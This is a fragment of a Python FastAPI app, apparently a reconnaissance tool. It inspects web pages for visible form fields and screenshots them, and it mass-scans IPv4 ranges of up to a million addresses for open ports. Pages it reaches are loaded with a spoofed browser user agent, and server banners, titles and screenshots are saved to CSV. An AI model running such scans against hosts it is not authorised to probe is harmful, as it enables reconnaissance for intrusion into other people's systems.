                    const v = el => !!(el.offsetWidth || el.offsetHeight);
                    return {title: document.title, url: location.href,
                        inputs: [...document.querySelectorAll('input, button, select, textarea')].filter(v).map(el => ({tag: el.tagName.toLowerCase(), type: el.type||'', name: el.name||'', id: el.id||'', placeholder: el.placeholder||'', text: (el.innerText||'').trim().slice(0,80), aria: el.getAttribute('aria-label')||''}))};
                }""")
                server = ""; status_code = 0
                if response:
                    status_code = response.status
                    try:
                        for k, v in (response.headers or {}).items():
                            if k.lower() == "server": server = str(v)[:80]; break
                    except Exception: pass
                shot = await page.screenshot()
                info["screenshot_b64"] = base64.b64encode(shot).decode()
                info["server"] = server; info["http_status"] = status_code
                rows = "".join(f"<tr><td>{i+1}</td><td>{f['tag']}</td><td>{f['type']}</td><td>{f['name']}</td><td>{f['id']}</td><td>{f['placeholder']}</td><td>{f['text']}</td><td>{f['aria']}</td></tr>" for i, f in enumerate(info["inputs"]))
                return f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="utf-8"><title>Inspect</title><style>body{{font-family:system-ui;background:#0f172a;color:#e2e8f0;padding:24px;max-width:1100px;margin:auto}}h1,h2{{color:#38bdf8}}table{{width:100%;border-collapse:collapse;font-size:12px;margin:12px 0}}th,td{{padding:6px;border-bottom:1px solid #334155;text-align:right}}th{{color:#38bdf8}}code{{background:#1e293b;padding:2px 6px;border-radius:4px}}a{{color:#38bdf8}}</style></head><body><h1>🕵️ Inspection Result</h1><p><b>URL:</b> <code>{info['url']}</code></p><p><b>Title:</b> <code>{info['title']}</code></p><p><b>Server:</b> <code>{info['server'] or '-'}</code></p><p><b>HTTP Status:</b> <code>{info['http_status']}</code></p><img src="data:image/png;base64,{info['screenshot_b64']}" style="max-width:100%;border-radius:8px"><h2>🔍 Fields ({len(info['inputs'])})</h2><table><thead><tr><th>#</th><th>tag</th><th>type</th><th>name</th><th>id</th><th>placeholder</th><th>text</th><th>aria</th></tr></thead><tbody>{rows}</tbody></table><p><a href="/">← Back</a></p></body></html>"""
            finally:
                await browser.close()
    except Exception as e:
        return f"""<!DOCTYPE html><html dir="rtl"><head><meta charset="utf-8"><title>Error</title><style>body{{font-family:system-ui;background:#0f172a;color:#f87171;padding:40px;max-width:800px;margin:auto}}pre{{background:#1e293b;padding:20px;border-radius:10px;border:1px solid #ef4444;color:#e2e8f0;white-space:pre-wrap}}a{{color:#38bdf8}}</style></head><body><h1>❌ Error</h1><pre dir="ltr" style="text-align:left">{str(e)[:1000]}</pre><p><a href="/">← Back</a></p></body></html>"""

# ========== IP RANGE SCANNER ==========
def _ip_to_int(ip):
    parts = ip.strip().split(".")
    if len(parts) != 4: raise ValueError("Invalid IPv4")
    nums = [int(p) for p in parts]
    if any(n < 0 or n > 255 for n in nums): raise ValueError("Octet out of range")
    return (nums[0]<<24) | (nums[1]<<16) | (nums[2]<<8) | nums[3]

def _int_to_ip(n):
    return f"{(n>>24)&0xFF}.{(n>>16)&0xFF}.{(n>>8)&0xFF}.{n&0xFF}"

def _quick_port_check(ip, port, timeout=2):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        result = sock.connect_ex((ip, port))
        sock.close()
        return result == 0
    except Exception:
        return False

async def _scan_one_range(browser, jid, ip, port, timeout=10000):
    res = {"ip": ip, "port": port, "server": "", "title": "", "http_status": 0, "status": "failed", "reason": "", "has_screenshot": False}
    alive = await asyncio.to_thread(_quick_port_check, ip, port, 2)
    if not alive:
        res["reason"] = "port closed"; return res
    ctx = None
    try:
        ctx = await browser.new_context(ignore_https_errors=True, viewport={"width": 1280, "height": 720}, user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36")
        page = await ctx.new_page()
        url = f"https://{ip}:{port}" if port == 443 else f"http://{ip}:{port}"
        response = None
        try:
            response = await page.goto(url, wait_until="domcontentloaded", timeout=timeout)
        except Exception as e:
            res["reason"] = str(e)[:80]; return res
        if response:
            res["http_status"] = response.status
            try:
                for k, v in (response.headers or {}).items():
                    if k.lower() == "server": res["server"] = str(v)[:80]; break
            except Exception: pass
        try: res["title"] = (await page.title() or "")[:120]
        except Exception: pass
        try:
            shot_dir = os.path.join(SHOT_DIR, "range_" + jid)
            os.makedirs(shot_dir, exist_ok=True)
            fname = f"{ip.replace('.','_')}_{port}.png"
            await page.screenshot(path=os.path.join(shot_dir, fname), full_page=False)
            res["has_screenshot"] = True
        except Exception: pass
        res["status"] = "ok"
    except Exception as e:
        res["reason"] = str(e)[:100]
    finally:
        if ctx:
            try: await ctx.close()
            except Exception: pass
    return res

@app.post("/start-range")
async def start_range(start_ip: str = Form(...), end_ip: str = Form(""), port: int = Form(80), batch_size: int = Form(100), concurrency: int = Form(3)):
    try:
        start = _ip_to_int(start_ip)
        end = _ip_to_int(end_ip) if end_ip.strip() else start + 1000000
    except Exception as e:
        raise HTTPException(400, f"Invalid IP: {e}")
    if end < start: raise HTTPException(400, "end < start")
    if batch_size < 1 or batch_size > 500: raise HTTPException(400, "batch 1-500")
    if port < 1 or port > 65535: raise HTTPException(400, "Invalid port")
    if concurrency < 1 or concurrency > 10: raise HTTPException(400, "concurrency 1-10")
    jid = str(uuid.uuid4())[:8]
    RANGE_JOBS[jid] = {"status":"pending","start_ip":start_ip,"end_ip":end_ip or "(unlimited)","port":port,"batch_size":batch_size,"concurrency":concurrency,"start_int":start,"end_int":end,"next_int":start,"last_ip":None,"processed":0,"batch_number":0,"results":[],"created_at":datetime.utcnow().isoformat()}
    _save_range()
    asyncio.create_task(_process_range_batch(jid))
    return {"job_id": jid}

@app.post("/continue-range/{jid}")
async def continue_range(jid: str):
    if jid not in RANGE_JOBS: raise HTTPException(404)
    job = RANGE_JOBS[jid]
    if job["next_int"] > job["end_int"]: raise HTTPException(400, "Range complete")
    job["status"] = "pending"
    _save_range()
    asyncio.create_task(_process_range_batch(jid))
    return {"ok": True}

@app.get("/status-range/{jid}")
async def status_range(jid: str):
    if jid not in RANGE_JOBS: raise HTTPException(404)
    return RANGE_JOBS[jid]

@app.get("/range-screenshot/{jid}/{ip}/{port}")
async def range_screenshot(jid: str, ip: str, port: int):
    path = os.path.join(SHOT_DIR, "range_" + jid, f"{ip.replace('.','_')}_{port}.png")
    if not os.path.exists(path): raise HTTPException(404)
    return FileResponse(path, media_type="image/png")

@app.get("/download-range/{jid}")
async def download_range(jid: str):
    job = RANGE_JOBS.get(jid)
    if not job: raise HTTPException(404)
    buf = io.StringIO(); w = csv.writer(buf)
    w.writerow(["IP","Port","Server","Title","HTTP_Status","Status","Reason"])
    for r in job["results"]:
        w.writerow([r.get("ip",""), r.get("port",""), r.get("server",""), r.get("title",""), r.get("http_status",""), r.get("status",""), r.get("reason","")])
    buf.seek(0)
    return StreamingResponse(iter([buf.getvalue()]), media_type="text/csv", headers={"Content-Disposition": f'attachment; filename="range_{jid}.csv"'})

async def _process_range_batch(jid):
    job = RANGE_JOBS[jid]
    job["status"] = "processing"
    job["batch_number"] = job.get("batch_number", 0) + 1
    batch_start = job["next_int"]
    batch_end = min(batch_start + job["batch_size"] - 1, job["end_int"])
    _save_range()
    sem = asyncio.Semaphore(job.get("concurrency", 3))
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True, args=["--no-sandbox","--disable-dev-shm-usage","--disable-gpu"])
        async def one(i):
            async with sem:
                ip = _int_to_ip(i)
                try:
                    res = await _scan_one_range(browser, jid, ip, job["port"])
                except Exception as e:
                    res = {"ip": ip, "port": job["port"], "server": "", "title": "", "http_status": 0, "status": "failed", "reason": str(e)[:80], "has_screenshot": False}
                job["results"].append(res)
                job["processed"] += 1
                job["last_ip"] = ip
                job["next_int"] = i + 1
                _save_range()
        try:
            await asyncio.gather(*[one(i) for i in range(batch_start, batch_end + 1)])
        finally:
            await browser.close()
    if job["next_int"] > job["end_int"]: job["status"] = "completed"
    else: job["status"] = "paused"
    _save_range()

if __name__ == "__main__":
    import uvicorn
    uvicorn.run(app, host="0.0.0.0", port=int(os.getenv("PORT", "8000")))
